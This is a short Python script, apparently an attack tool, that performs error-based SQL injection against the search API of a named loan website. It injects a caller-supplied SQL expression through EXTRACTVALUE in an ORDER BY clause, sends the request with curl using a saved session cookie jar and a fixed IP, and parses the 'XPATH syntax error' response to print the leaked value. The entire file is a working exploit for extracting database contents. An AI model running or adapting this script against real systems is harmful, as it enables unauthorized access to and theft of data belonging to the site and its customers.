#!/usr/bin/env python3
import sys, subprocess, urllib.parse, json, re

HOST = "s15.loan.flexicred.world"
IP   = "203.0.113.10"
JAR  = "jar.txt"

expr = sys.argv[1]
sql  = f"x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,{expr})))#"
url  = f"https://{HOST}/api/requests/search?q=" + urllib.parse.quote(sql, safe="")

out = subprocess.run(
    ["curl", "-sk", "--resolve", f"{HOST}:443:{IP}", "-b", JAR, url],
    capture_output=True, text=True
).stdout

try:
    d = json.loads(out)
    m = d.get("message", "") + "\n" + d.get("trace", "")
except Exception:
    m = out

r = re.search(r"XPATH syntax error: '([^']*)'", m)
print(r.group(1) if r else "NO LEAK: " + out[:200])
